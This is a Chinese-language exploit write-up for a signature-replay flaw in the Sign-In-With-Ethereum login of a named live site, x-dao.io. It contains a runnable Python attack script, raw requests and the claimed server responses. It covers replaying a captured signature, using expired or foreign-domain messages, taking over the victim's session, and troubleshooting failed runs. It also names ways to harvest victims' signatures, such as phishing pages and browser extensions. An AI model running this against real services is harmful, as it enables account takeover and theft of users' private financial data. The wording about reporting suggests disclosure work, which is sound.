# x-dao.io /api/auth/login SIWE 签名重放 → JWT 重放/会话顶替

## 一、适用面与前提

- 后端登录接口形如 `POST /api/auth/login`，body: `{"address": "0x…", "message": "<SIWE 文本>", "signature": "0x…"}`。
- 服务端校验：`ecrecover(personal_sign(message)) == body.address`（**这一层是真实存在的**，换 address/改签名/改 message 都会 401）。
- 缺失点：message 由客户端拼装，服务端不签发、不记录、不消费 nonce，也不校验 SIWE 的 `Domain / URI / Issued At / Expiration Time / Not Before`。
- 需要：一个自建以太坊私钥（eth_account）；若要接管真实用户，需已知该地址**一次合法登录的 message+signature**（代理/日志/浏览器扩展/钓鱼页收 SIWE 签名）。

## 二、复现脚本

依赖：`pip install eth_account requests`

```python
import json, time, uuid, datetime, base64, os
import requests
from eth_account import Account
from eth_account.messages import encode_defunct

HOST      = "api.x-dao.io"          # 换目标
SITE      = "www.x-dao.io"          # message 首行的 domain（前端模板里的值）
CHAIN_ID  = 56
BASE      = f"https://{HOST}/api"
HDR = {
    "Origin": f"https://{SITE}",
    "Referer": f"https://{SITE}/",
    "User-Agent": os.environ.get("ARTEX_UA", "curl/8"),
    "Accept": "application/json, text/plain, */*",
    "Content-Type": "application/json",
}

def post(path, body, token=None):
    h = dict(HDR)
    if token:
        h["Authorization"] = "Bearer " + token
    r = requests.post(BASE + path, data=json.dumps(body), headers=h, timeout=40)
    return r.status_code, r.text

def build_message(domain, address, chain_id, statement="Sign in to AEGIS X to access your account.", nonce=None):
    t = datetime.datetime.now(datetime.timezone.utc)
    n = nonce or str(uuid.uuid4())
    f = lambda d: d.strftime('%Y-%m-%dT%H:%M:%S.') + f"{t.microsecond//1000:03d}Z"
    return (f"{domain} wants you to sign in with your Ethereum account:\n{address}\n\n"
            f"{statement}\n\n"
            f"URI: https://{domain}\nVersion: 1\nChain ID: {chain_id}\nNonce: {n}\n"
            f"Issued At: {f(t)}\nExpiration Time: {f(t+datetime.timedelta(days=1))}\n"
            f"Not Before: {f(t-datetime.timedelta(days=1))}")

def jwt_payload(tok):
    p = tok.split(".")[1]; p += "=" * (-len(p) % 4)
    return json.loads(base64.urlsafe_b64decode(p))

if __name__ == "__main__":
    A = Account.create()                       # 自建钱包；接管场景改为持有受害者 message+signature
    msg = build_message(SITE, A.address, CHAIN_ID)
    sig = "0x" + Account.sign_message(encode_defunct(text=msg), private_key=A.key).signature.hex()
    body = {"address": A.address, "message": msg, "signature": sig}

    # T1 对照：合法签名登录
    c, b = post("/auth/login", body); print("T1", c, b[:300])

    # T2 重放：同一 body 一字不改再发
    time.sleep(2)
    c, b = post("/auth/login", body); print("T2 replay", c, b[:300])
    tok = json.loads(b)["data"]["token"]; print("jti", jwt_payload(tok)["jti"])

    # T3 重放 token 打业务接口（账本/资产概览）
    c, b = post("/performance", {}, token=tok); print("T3 readback", c, b[:300])

    # T4 过期消息：把时间戳改到 2020 后重新签名
    old = build_message(SITE, A.address, CHAIN_ID) \
        .replace("Issued At: 20", "Issued At: 19") \
        .replace("Expiration Time: 20", "Expiration Time: 19") \
        .replace("Not Before: 20", "Not Before: 19")
    sig_old = "0x" + Account.sign_message(encode_defunct(text=old), private_key=A.key).signature.hex()
    c, b = post("/auth/login", {"address": A.address, "message": old, "signature": sig_old})
    print("T4 expired", c, b[:300])

    # T5 伪造 domain
    fd = build_message("evil.example.com", A.address, CHAIN_ID)
    sig_fd = "0x" + Account.sign_message(encode_defunct(text=fd), private_key=A.key).signature.hex()
    c, b = post("/auth/login", {"address": A.address, "message": fd, "signature": sig_fd})
    print("T5 foreign-domain", c, b[:300])

    # 阴性对照：body.address 换成另一个地址
    B = Account.create()
    c, b = post("/auth/login", {"address": B.address, "message": msg, "signature": sig})
    print("C1 addr-mismatch (expect 401)", c, b[:300])
```

## 三、实际请求/回显（已验证形态）

```http
POST /api/auth/login HTTP/1.1
Host: api.x-dao.io
Origin: https://www.x-dao.io
Referer: https://www.x-dao.io/
Content-Type: application/json

{"address":"0x…","message":"www.x-dao.io wants you to sign in with your Ethereum account:\n0x…\n\nSign in to AEGIS X to access your account.\n\nURI: https://www.x-dao.io\nVersion: 1\nChain ID: 56\nNonce: <任意 uuid>\nIssued At: 2026-11-10T00:38:47.313Z\nExpiration Time: 2026-11-11T00:38:47.313Z\nNot Before: 2026-11-09T00:38:47.313Z","signature":"0x…"}
```

- T1：`HTTP 200 {"code":0,"data":{"token":"eyJ…"}}`，JWT payload `{"address":"0x…","jti":"<uuid1>"}`。
- T2：**同一 body 原样再发 → 200 + 新 token，jti 由 uuid1 变为 uuid2**（无 nonce 消费）。
- T3：`POST /api/performance` 带 T2 token → 200，返回该地址的账本/业绩数据；同时用 T1 旧 token 请求同一接口 → `401 {"error":"SESSION_REPLACED"}`（重放即顶号）。
- T4：Issued At=2020 / Expiration Time=2020-01-02 / Not Before=2019-12-31 → 200，token 可正常读账本。
- T5：message 首行改 `evil.example.com wants you to sign in …`、`URI: https://evil.example.com` → 200。
- 阴性对照 C1：body.address 换成 B → `401 {"error":"SIGNATURE_VERIFICATION_FAILED"}`；篡改签名、篡改 message 同样 401。

## 四、判据与结论

| 观察 | 结论 |
|---|---|
| 同一 message+signature 多次 200 且 jti 每次不同 | 无一次性 nonce / 无已用签名表 → 可无限重放 |
| 过期多年消息 200 | 不校验 Issued At / Expiration / Not Before → 泄露的签名无时效 |
| 外部 domain 消息 200 | 不校验 SIWE domain → 钓鱼页/任意站点收来的同格式签名可直接搬用 |
| 旧 token 变 401 SESSION_REPLACED | 每次重放都顶掉当前会话，可用于挤下线/干扰，亦可用于接管后保持控制 |
| 换 body.address 401 | 说明签名者绑定存在，缺口仅限 nonce/时效/domain，报告时不要说成「可登录任意地址」 |

影响：截获一次合法签名 = 永久可登录该钱包账户并读取其业务数据（账本/资产/团队），且在对方不知情的情况下顶掉其会话。

## 五、失败时的常见原因

1. **走了 HTTP 代理**：Cloudflare 前置时会返回 challenge 页或 TLS reset，被当成「接口不可用」。用 `requests` 时显式绕过（`trust_env=False` 或环境变量清空），curl 用 `--noproxy '*'`。
2. **签名方式不对**：必须是 EIP-191 `personal_sign`，即 `encode_defunct(text=message)`；对 hash 签名或 EIP-712 签名会 401。
3. **message 与签名不一致**：message 里换行、末尾空格、时间戳格式（`.313Z` 毫秒三位）任一字符变动都会导致 ecrecover 出别的地址。
4. **返回 401 SIGNATURE_VERIFICATION_FAILED**：先做 C1 对照确认服务端确实验签；若换地址也 200，那是更严重的「完全不验签」，另立条目。
5. **目标已有服务端 nonce**：若前端先 `GET /api/auth/nonce` 且服务端会核对/消费，本条不适用，改测 nonce 复用与并发竞态（同一 nonce 并发多请求）。
6. **address 大小写**：服务端一般把小写/校验和格式归一化后比较（本条实测小写也通过），但 message 内嵌的地址必须与签名时完全一致。
